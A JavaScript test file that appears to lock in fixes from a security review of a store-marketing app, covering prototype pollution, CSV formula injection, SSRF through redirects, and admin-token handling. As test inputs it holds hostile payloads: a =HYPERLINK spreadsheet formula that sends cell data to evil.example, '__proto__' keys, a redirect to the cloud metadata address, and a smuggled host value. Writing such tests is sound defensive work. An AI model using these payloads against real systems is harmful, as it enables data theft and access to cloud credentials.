'use strict';
// Holes found in the December 2026 review, each kept closed by a test.
const test = require('node:test');
const assert = require('node:assert/strict');
const sp = require('../smart-popups');
const profiles = require('../profiles');
const automations = require('../automations');
const auth = require('../auth');

test('smart popup results: a popup name from the browser cannot reach Object.prototype', () => {
    const rows = ['popup_shown', 'popup_closed', 'popup_submitted'].map((type, i) => ({ vid: 'v' + i, type, props: { popup: 'smart', concern: '__proto__' }, ts: new Date() }));
    rows.push({ vid: 'v9', type: 'popup_shown', props: { popup: 'smart', concern: 'constructor' }, ts: new Date() });
    rows.push({ vid: 'v8', type: 'popup_shown', props: { popup: 'smart', concern: 'delivery' }, ts: new Date() });
    const r = sp.tally(rows);
    assert.equal(r.total.shown, 1);
    assert.equal(r.by.delivery.shown, 1);
    for (const k of ['shown', 'closed', 'numbers', 'orders', 'a', 'b']) assert.equal(Object.prototype.hasOwnProperty.call(Object.prototype, k), false, k + ' leaked onto Object.prototype');
    assert.equal({}.closed, undefined);
});

test('contacts export: a name that is a spreadsheet formula is written as text', () => {
    const out = profiles.csv([{ id: 1, first_name: '=HYPERLINK("https://evil.example/?"&E2,"View")', last_name: '@SUM(1+1)', phone: '+919876543210', email: '-2+3@x.example', total_spent: -12.5, orders_count: 3 }]);
    const line = out.split('\n')[1];
    assert.ok(line.includes('"\'=HYPERLINK(""https://evil.example/?""&E2,""View"")"'), line);
    assert.ok(line.includes("'@SUM(1+1)"), line);
    assert.ok(line.includes("'-2+3@x.example"), line);
    assert.ok(line.includes(',+919876543210,'), 'a phone number stays as it is');
    assert.ok(line.includes(',-12.5,'), 'a negative amount stays a number');
});

test('product check: asked only from the store\'s own myshopify.com address, redirects checked', async () => {
    const seen = [];
    const answer = (status, headers, body) => ({ status, ok: status >= 200 && status < 300, headers: { get: (k) => headers[k] || null }, json: async () => body });
    const product = { id: 555, price: 49900, available: true };
    // forwarded to the store's main domain: followed
    let r = await automations.fetchProductJson(async (url, opts) => {
        seen.push([url, opts.redirect]);
        return url.includes('myshopify.com') ? answer(301, { location: 'https://www.brand.example/products/tee.js' }, null) : answer(200, {}, product);
    }, 'brand-store', 'tee');
    assert.deepEqual(r.product, product);
    assert.deepEqual(seen, [['https://brand-store.myshopify.com/products/tee.js', 'manual'], ['https://www.brand.example/products/tee.js', 'manual']]);
    // a redirect to plain http (for example the cloud metadata address) is refused
    r = await automations.fetchProductJson(async () => answer(302, { location: 'http://169.254.169.254/latest/meta-data/' }, null), 'brand-store', 'tee');
    assert.equal(r.error, 'redirect is not https');
    // endless redirects stop
    r = await automations.fetchProductJson(async (url) => answer(302, { location: url + '?' }, null), 'brand-store', 'tee');
    assert.equal(r.error, 'too many redirects');
    // a store id that is not a host name never becomes a request
    let called = false;
    r = await automations.fetchProductJson(async () => { called = true; return answer(200, {}, product); }, 'evil.example/x?', 'tee');
    assert.equal(called, false);
    assert.ok(r.error);
});

test('master admin token is read from the Authorization header only', () => {
    process.env.SESSION_SECRET = process.env.SESSION_SECRET || 'test-only-session-secret-0123456789';
    const token = auth.issueSuperToken();
    const run = (req) => { let status = 200, passed = false; auth.requireSuper(Object.assign({ get: () => '', query: {}, body: {} }, req), { status: (s) => { status = s; return { json: () => {} }; } }, () => { passed = true; }); return { status, passed }; };
    assert.equal(run({ get: (h) => (h === 'Authorization' ? 'Bearer ' + token : '') }).passed, true);
    assert.equal(run({ query: { token } }).status, 403);
    assert.equal(run({ body: { token } }).status, 403);
});
